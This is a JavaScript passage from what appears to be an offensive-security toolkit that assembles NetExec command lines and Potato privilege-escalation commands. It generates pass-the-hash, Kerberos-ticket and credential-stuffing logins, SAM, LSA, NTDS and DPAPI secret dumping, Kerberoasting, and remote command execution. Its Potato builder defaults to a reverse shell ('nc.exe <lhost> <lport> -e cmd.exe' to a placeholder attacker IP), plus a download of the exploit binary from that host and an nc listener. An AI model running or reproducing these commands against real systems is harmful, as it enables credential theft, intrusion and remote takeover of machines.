    var ctx = (bctx && bctx.context) || {};
    var pe = (OBOL.command && OBOL.command.PREVIEW_EXAMPLES) || {};
    var scopeInfo = resolveNxcScope(norm, bctx, eng, facts);
    var dotInfo = resolveNxcPortDots(bctx, facts, eng);

    var warnings = [];
    var missing = [];
    var usedPlaceholders = false;
    var parts = [];

    var ccache = text(norm.ccache || ctx.ccache || '').trim();
    if (authMode === 'kerberos-cache' && ccache && proto !== 'nfs' && proto !== 'vnc' && proto !== 'ftp' && proto !== 'ssh') {
      parts.push('KRB5CCNAME=' + sq(ccache));
    }

    parts.push('nxc');
    parts.push(proto);
    scopeInfo.targets.forEach(function (t) { parts.push(sq(t)); });

    var effPort = text(norm.port || '').trim();
    if (!effPort && dotInfo.customPortByProto[proto]) effPort = String(dotInfo.customPortByProto[proto]);
    if (effPort) { parts.push('--port'); parts.push(sq(effPort)); }

    var localAuthAllowed = (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'rdp' || proto === 'wmi');
    var domainAllowed = (proto === 'smb' || proto === 'ldap' || proto === 'winrm' || proto === 'mssql' || proto === 'rdp' || proto === 'wmi');
    var kerbAllowed = (proto === 'smb' || proto === 'ldap' || proto === 'winrm' || proto === 'mssql' || proto === 'rdp' || proto === 'wmi');
    var useLocal = localAuthAllowed && truthy(norm.localAuth);
    var domVal = (!useLocal && domainAllowed) ? text(norm.domain || '').trim() : '';
    var kdcVal = text(norm.kdcHost || ctx.dcIp || '').trim();

    function reqVal(v, label, placeholder) {
      var s = text(v || '').trim();
      if (s) return sq(s);
      missing.push(label);
      usedPlaceholders = true;
      return placeholder;
    }

    if (proto === 'nfs') {
      if (authMode !== 'anonymous' && authMode !== 'guest') {
        warnings.push('NFS exports authenticate by client IP and UID/GID rather than username/password flags; omitting -u/-p.');
      }
    } else if (proto === 'vnc') {
      if (authMode === 'anonymous' || authMode === 'guest') {
        parts.push('-p', "''");
      } else if (authMode === 'cred-stuffing') {
        parts.push('-p', reqVal(norm.passwordsFile, 'Passwords file', 'passwords.txt'));
      } else {
        parts.push('-p', reqVal(norm.password, 'VNC Password', sq(pe.password || '<password>')));
      }
    } else {
      if (authMode === 'anonymous') {
        parts.push('-u', "''", '-p', "''");
      } else if (authMode === 'guest') {
        parts.push('-u', 'guest', '-p', "''");
        if (domVal) parts.push('-d', sq(domVal));
        else if (useLocal) parts.push('--local-auth');
      } else if (authMode === 'password') {
        if (domVal) parts.push('-d', sq(domVal));
        parts.push('-u', reqVal(norm.username, 'Username', '<username>'));
        parts.push('-p', reqVal(norm.password, 'Password', '<password>'));
        if (useLocal) parts.push('--local-auth');
      } else if (authMode === 'ntlm') {
        if (proto === 'ssh' || proto === 'ftp') {
          warnings.push(proto.toUpperCase() + ' does not support NTLM Pass-the-Hash (-H); switch to Password or SSH Key.');
          parts.push('-u', reqVal(norm.username, 'Username', '<username>'));
          parts.push('-p', reqVal(norm.password, 'Password', '<password>'));
        } else {
          if (domVal) parts.push('-d', sq(domVal));
          parts.push('-u', reqVal(norm.username, 'Username', '<username>'));
          parts.push('-H', reqVal(norm.hash, 'NT hash', '<nt-hash>'));
          if (useLocal) parts.push('--local-auth');
        }
      } else if (authMode === 'kerberos-cache') {
        if (!kerbAllowed) {
          warnings.push(proto.toUpperCase() + ' does not support Kerberos (-k); switch to Password or SSH Key.');
        } else {
          if (domVal) parts.push('-d', sq(domVal));
          parts.push('-k', '--use-kcache');
          if (kdcVal) parts.push('--kdcHost', sq(kdcVal));
          if (truthy(norm.doUnpac) && proto === 'smb') parts.push('--unpac');
        }
      } else if (authMode === 'kerberos-aes') {
        if (!kerbAllowed) {
          warnings.push(proto.toUpperCase() + ' does not support Kerberos AES (--aesKey).');
        } else {
          if (domVal) parts.push('-d', sq(domVal));
          parts.push('-u', reqVal(norm.username, 'Username', '<username>'));
          parts.push('--aesKey', reqVal(norm.aesKey, 'Kerberos AES key', '<aes-key>'));
          parts.push('-k');
          if (kdcVal) parts.push('--kdcHost', sq(kdcVal));
        }
      } else if (authMode === 'pkinit-cert') {
        if (proto === 'ssh' || proto === 'ftp' || proto === 'rdp') {
          warnings.push(proto.toUpperCase() + ' does not support PKINIT (--pfx-cert); use SMB, LDAP, WinRM, MSSQL, or WMI.');
        } else {
          if (domVal) parts.push('-d', sq(domVal));
          if (text(norm.username).trim()) parts.push('-u', sq(text(norm.username).trim()));
          if (text(norm.pfxBase64).trim()) {
            parts.push('--pfx-base64', sq(text(norm.pfxBase64).trim()));
          } else if (text(norm.pemCert).trim() || text(norm.pemKey).trim()) {
            parts.push('--pem-cert', reqVal(norm.pemCert, 'PEM cert', 'cert.pem'));
            parts.push('--pem-key', reqVal(norm.pemKey, 'PEM key', 'key.pem'));
          } else {
            parts.push('--pfx-cert', reqVal(norm.pfxCert, 'PFX certificate', 'admin.pfx'));
            if (text(norm.pfxPass).trim()) parts.push('--pfx-pass', sq(text(norm.pfxPass).trim()));
          }
          if (truthy(norm.doSchannel) && proto === 'ldap') parts.push('--schannel');
          else if (kdcVal) parts.push('--kdcHost', sq(kdcVal));
          if (truthy(norm.doUnpac) && (proto === 'smb' || proto === 'ldap' || proto === 'winrm' || proto === 'mssql' || proto === 'wmi')) {
            parts.push('--unpac');
          }
        }
      } else if (authMode === 'laps-auto') {
        if (proto !== 'smb' && proto !== 'winrm') {
          warnings.push('LAPS auto-login (--laps) is supported on SMB and WinRM; switch protocol to SMB or WinRM.');
        } else {
          if (domVal) parts.push('-d', sq(domVal));
          if (text(norm.username).trim()) parts.push('-u', sq(text(norm.username).trim()));
          if (text(norm.hash).trim() && !text(norm.password).trim()) parts.push('-H', sq(text(norm.hash).trim()));
          else if (text(norm.password).trim()) parts.push('-p', sq(text(norm.password).trim()));
          else if (ctx.hasKerberos) parts.push('-k', '--use-kcache');
          parts.push('--laps');
          if (text(norm.lapsAdmin).trim()) parts.push(sq(text(norm.lapsAdmin).trim()));
        }
      } else if (authMode === 'ssh-key') {
        if (proto !== 'ssh') {
          warnings.push('SSH private key (--key-file) applies only to the ssh protocol.');
        } else {
          parts.push('-u', reqVal(norm.username, 'SSH Username', 'root'));
          parts.push('--key-file', reqVal(norm.keyFile, 'SSH Private Key', 'id_rsa'));
          if (text(norm.password).trim()) parts.push('-p', sq(text(norm.password).trim()));
        }
      } else if (authMode === 'cred-stuffing') {
        if (domVal) parts.push('-d', sq(domVal));
        parts.push('-u', reqVal(norm.username, 'Users list file', 'users.txt'));
        parts.push('-p', reqVal(norm.passwordsFile || norm.password, 'Passwords list file', 'passwords.txt'));
        if (useLocal) parts.push('--local-auth');
        parts.push('--no-bruteforce', '--continue-on-success');
      }
    }

    if (scopeInfo.kerberosConverted) {
      warnings.push('Kerberos SPN Guard: auto-promoted raw target IP to FQDN (' + scopeInfo.targetArg + ') because Kerberos tickets fail against raw IP addresses.');
    } else if (scopeInfo.missingFqdn && (authMode === 'kerberos-cache' || authMode === 'kerberos-aes')) {
      warnings.push('Kerberos Warning: target is still a raw IP or short name without domain suffix; set an FQDN in Targets or /etc/hosts so KDC SPN lookup succeeds.');
    }

    if (proto === 'mssql') {
      warnings.push(useLocal
        ? 'MSSQL SQL-Auth Active (--local-auth): authenticating against native SQL Server logins (such as sa).'
        : 'MSSQL Windows-Auth Active (default): authenticating via AD/Windows account. Toggle Local / SQL Auth (--local-auth) for SQL-native logins like sa.');
    }

    // Global transport & spray switches
    if (truthy(norm.continueOnSuccess) && authMode !== 'cred-stuffing') parts.push('--continue-on-success');
    if (truthy(norm.noBruteforce) && authMode !== 'cred-stuffing') parts.push('--no-bruteforce');
    var dnsSrv = text(norm.dnsServer || '').trim();
    if (!dnsSrv && truthy(norm.doBloodhound) && proto === 'ldap' && kdcVal) dnsSrv = kdcVal;
    if (dnsSrv) parts.push('--dns-server', sq(dnsSrv));
    if (truthy(norm.dnsTcp)) parts.push('--dns-tcp');
    if (text(norm.threads).trim()) parts.push('-t', sq(text(norm.threads).trim()));
    if (text(norm.timeout).trim()) parts.push('--timeout', sq(text(norm.timeout).trim()));
    if (text(norm.jitter).trim()) parts.push('--jitter', sq(text(norm.jitter).trim()));

    // Built-in protocol switches
    if (truthy(norm.doShares) && (proto === 'smb' || proto === 'nfs')) parts.push('--shares');
    if (truthy(norm.doNfsEnumShares) && proto === 'nfs') parts.push('--enum-shares');
    if (truthy(norm.doUsers) && (proto === 'smb' || proto === 'ldap')) parts.push('--users');
    if (truthy(norm.doActiveUsers) && proto === 'ldap') parts.push('--active-users');
    if (truthy(norm.doGroups)) {
      if (proto === 'smb') parts.push('--local-groups');
      else if (proto === 'ldap') parts.push('--groups');
    }
    if (truthy(norm.doLoggedOnUsers) && proto === 'smb') parts.push('--loggedon-users');
    if (truthy(norm.doPassPol) && proto === 'smb') parts.push('--pass-pol');
    if (truthy(norm.doPso) && proto === 'ldap') parts.push('--pso');
    if (truthy(norm.doRidBrute) && proto === 'smb') parts.push('--rid-brute');
    if (truthy(norm.doLaps) && authMode !== 'laps-auto' && (proto === 'smb' || proto === 'winrm')) parts.push('--laps');
    if (truthy(norm.doGmsa) && proto === 'ldap') parts.push('--gmsa');
    if (truthy(norm.doSam) && (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'wmi')) parts.push('--sam');
    if (truthy(norm.doLsa) && (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'wmi')) parts.push('--lsa');
    if (truthy(norm.doNtds) && (proto === 'smb' || proto === 'wmi')) {
      parts.push('--ntds');
      if (text(norm.ntdsMethod).trim() === 'vss') parts.push('vss');
      if (text(norm.ntdsUser).trim() && proto === 'smb') parts.push('--user', sq(text(norm.ntdsUser).trim()));
    }
    if (truthy(norm.doDpapi) && (proto === 'smb' || proto === 'winrm' || proto === 'wmi')) {
      parts.push('--dpapi');
      if (text(norm.dpapiMkfile).trim()) parts.push('--mkfile', sq(text(norm.dpapiMkfile).trim()));
    }
    if (truthy(norm.doSccm) && (proto === 'smb' || proto === 'wmi')) parts.push('--sccm');
    if (truthy(norm.doDelegation) && proto === 'ldap') parts.push('--trusted-for-delegation', '--find-delegation');
    if (truthy(norm.doAsrep) && proto === 'ldap') {
      parts.push('--asreproast', sq(text(norm.asrepOut || 'loot/asrep.hashes').trim()));
    }
    if (truthy(norm.doKerberoast) && proto === 'ldap') {
      parts.push('--kerberoasting', sq(text(norm.kerbOut || 'loot/kerberoast.hashes').trim()));
    }
    if (truthy(norm.doBloodhound) && proto === 'ldap') {
      parts.push('--bloodhound', '-c', sq(text(norm.bhCollection || 'All').trim()));
    }
    if (truthy(norm.doSudoCheck) && proto === 'ssh') parts.push('--sudo-check');
    if (truthy(norm.doFtpLs) && (proto === 'ftp' || proto === 'nfs')) {
      parts.push('--ls');
      if (text(norm.lsPath).trim()) parts.push(sq(text(norm.lsPath).trim()));
    }
    if (truthy(norm.doRdpScreenshot) && (proto === 'rdp' || proto === 'vnc')) {
      parts.push('--screenshot', '--screentime', sq(text(norm.screentime || '10').trim()));
    }
    if (truthy(norm.doMssqlQuery) && proto === 'mssql') {
      parts.push('-q', reqVal(norm.mssqlQuery, 'SQL query', "'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(\\'sysadmin\\');'"));
    }
    if (truthy(norm.doExecCmd) && (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'ssh' || proto === 'rdp' || proto === 'wmi')) {
      parts.push('-x', reqVal(norm.command, 'OS command', "'whoami /all'"));
    }
    if (truthy(norm.doExecPs) && (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'rdp' || proto === 'wmi')) {
      parts.push('-X', reqVal(norm.powershell, 'PowerShell command', "'$PSVersionTable'"));
    }
    if (text(norm.execMethod).trim() && (proto === 'smb' || proto === 'wmi') && (truthy(norm.doExecCmd) || truthy(norm.doExecPs))) {
      parts.push('--exec-method', sq(text(norm.execMethod).trim()));
    }
    if (truthy(norm.noOutput) && (truthy(norm.doExecCmd) || truthy(norm.doExecPs))) {
      parts.push('--no-output');
    }
    if (truthy(norm.doPutFile) || text(norm.putFileSrc).trim() || text(norm.putFileDst).trim()) {
      if (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'ssh' || proto === 'nfs') {
        parts.push('--put-file', reqVal(norm.putFileSrc, 'Local source file', 'payload.bin'), reqVal(norm.putFileDst, 'Remote destination', 'C:\\Windows\\Temp\\payload.bin'));
      } else if (proto === 'ftp') {
        parts.push('--put', reqVal(norm.putFileSrc, 'Local source file', 'payload.bin'), reqVal(norm.putFileDst, 'Remote destination', 'payload.bin'));
      }
    }
    if (truthy(norm.doGetFile) || text(norm.getFileSrc).trim() || text(norm.getFileDst).trim()) {
      if (proto === 'smb' || proto === 'winrm' || proto === 'mssql' || proto === 'ssh' || proto === 'wmi' || proto === 'nfs') {
        parts.push('--get-file', reqVal(norm.getFileSrc, 'Remote source file', 'C:\\Users\\Administrator\\Desktop\\proof.txt'), reqVal(norm.getFileDst, 'Local destination', 'loot/proof.txt'));
      } else if (proto === 'ftp') {
        parts.push('--get', reqVal(norm.getFileSrc, 'Remote source file', 'backup.zip'));
      }
    }

    // Active -M modules & dynamic -o KEY=VALUE options
    var activeMods = parseSelectedModules(norm, proto);
    activeMods.forEach(function (m) {
      parts.push('-M', sq(m));
    });

    var optPairs = [];
    var seenOpt = {};
    var optMap = (norm.moduleOptionsMap && typeof norm.moduleOptionsMap === 'object') ? norm.moduleOptionsMap : {};
    var cat = nxcStationCatalog();
    if (cat && Array.isArray(cat.modules) && activeMods.length) {
      activeMods.forEach(function (mName) {
        var meta = cat.modules.filter(function (x) { return x.name.toLowerCase() === mName.toLowerCase(); })[0];
        if (!meta || !Array.isArray(meta.options)) return;
        meta.options.forEach(function (o) {
          var scopedKey = mName + ':' + o.key;
          var val = optMap[scopedKey] !== undefined ? optMap[scopedKey] : optMap[o.key];
          if (val !== undefined && text(val).trim() !== '') {
            var kv = o.key + '=' + text(val).trim();
            if (!seenOpt[kv]) { seenOpt[kv] = 1; optPairs.push(kv); }
          }
        });
      });
    }
    if (text(norm.moduleOptions).trim()) {
      text(norm.moduleOptions).split(/\r?\n/).forEach(function (line) {
        var kv = line.trim();
        if (kv && kv.indexOf('=') > 0 && !seenOpt[kv]) {
          seenOpt[kv] = 1;
          optPairs.push(kv);
        }
      });
    }
    if (optPairs.length) {
      parts.push('-o');
      optPairs.forEach(function (kv) { parts.push(sq(kv)); });
    }

    var cmd = parts.filter(Boolean).join(' ').replace(/\s+/g, ' ').trim();
    return {
      ok: missing.length === 0,
      cmd: cmd,
      missing: missing,
      usedPlaceholders: usedPlaceholders,
      isPreviewFallback: Boolean(scopeInfo.unbound || usedPlaceholders),
      unbound: scopeInfo.unbound,
      warnings: warnings,
      activeProto: proto,
      authMode: authMode,
      activeModules: activeMods,
      scope: scopeInfo,
      portDots: dotInfo
    };
  }

  function potatoStationCatalog() {
    return OBOL.POTATO_STATION || null;
  }

  function compilePotatoStation(state, context) {
    state = state || {};
    var cat = potatoStationCatalog();
    var engs = (cat && cat.engines) || [];
    var eng = engs.filter(function (e) { return e.id === state.engine; })[0] || engs[0] || { id: 'godpotato-net4', bin: 'GodPotato-NET4.exe', flag: '-cmd' };
    var ctx = (context && context.context) || {};
    var lhost = state.lhost || ctx.lhost || '198.51.100.5';
    var lport = String(state.lport || ctx.lport || ((OBOL.ports && OBOL.ports.DEFAULT_LPORT) || '443'));
    var httpPort = String(state.httpPort || ctx.httpPort || ((OBOL.ports && OBOL.ports.DEFAULT_HTTP_PORT) || '80'));
    var auth = lhost + (httpPort === '80' ? '' : (':' + httpPort));
    var workDir = state.workDir || 'C:\\Windows\\Tasks';
    var binPath = workDir + '\\' + eng.bin;
    var mode = state.mode || 'revshell';
    var innerCmd = state.customCmd || 'cmd /c whoami /all';
    if (mode === 'whoami') innerCmd = 'cmd /c whoami';
    else if (mode === 'revshell') innerCmd = workDir + '\\nc.exe ' + lhost + ' ' + lport + ' -e cmd.exe';
    var runCmd = '';
    if (eng.id.indexOf('printspoofer') === 0) runCmd = binPath + ' -i -c "' + innerCmd + '"';
    else if (eng.id === 'sweetpotato') runCmd = binPath + ' -p cmd.exe -a "/c ' + innerCmd + '"';
    else if (eng.id === 'juicypotatong') runCmd = binPath + ' -t * -p "cmd.exe" -a "/c ' + innerCmd + '"';
    else runCmd = binPath + ' -cmd "' + innerCmd + '"';
    return {
      ok: true,
      engine: eng,
      lhost: lhost,
      lport: lport,
      httpPort: httpPort,
      kaliServeCmd: ((parseInt(httpPort, 10) > 0 && parseInt(httpPort, 10) < 1024) ? 'sudo ' : '') + 'python3 -m http.server ' + httpPort + ' --directory ~/.obol/arsenal/www',
      stageCmd: 'iwr -Uri http://' + auth + '/' + eng.bin + ' -OutFile ' + binPath + ' -UseBasicParsing',
      listenerCmd: ((parseInt(lport, 10) > 0 && parseInt(lport, 10) < 1024) ? 'sudo ' : '') + 'rlwrap -cAr nc -lvnp ' + lport,
      cmd: runCmd
    };
  }

  OBOL.toolkit = {
    recipesFor: recipesFor,
    recipeById: recipeById,
    applyRecipe: applyRecipe,
    matchingRecipe: matchingRecipe,
    glossCommand: glossCommand,
    glossToolName: glossToolName,
    tokenize: tokenize,
    hasGlossary: hasGlossary,
    stations: stations,
    stationById: stationById,
    stationBuilders: stationBuilders,
    carryShared: carryShared,
    defaultEngine: defaultEngine,
    nxcStationCatalog: nxcStationCatalog,
    potatoStationCatalog: potatoStationCatalog,
    compilePotatoStation: compilePotatoStation,
    resolveNxcPortDots: resolveNxcPortDots,
    resolveNxcTargetFqdn: resolveNxcTargetFqdn,
    resolveNxcScope: resolveNxcScope,
    compileNxcStation: compileNxcStation
  };
})(typeof globalThis !== 'undefined' ? globalThis : this);
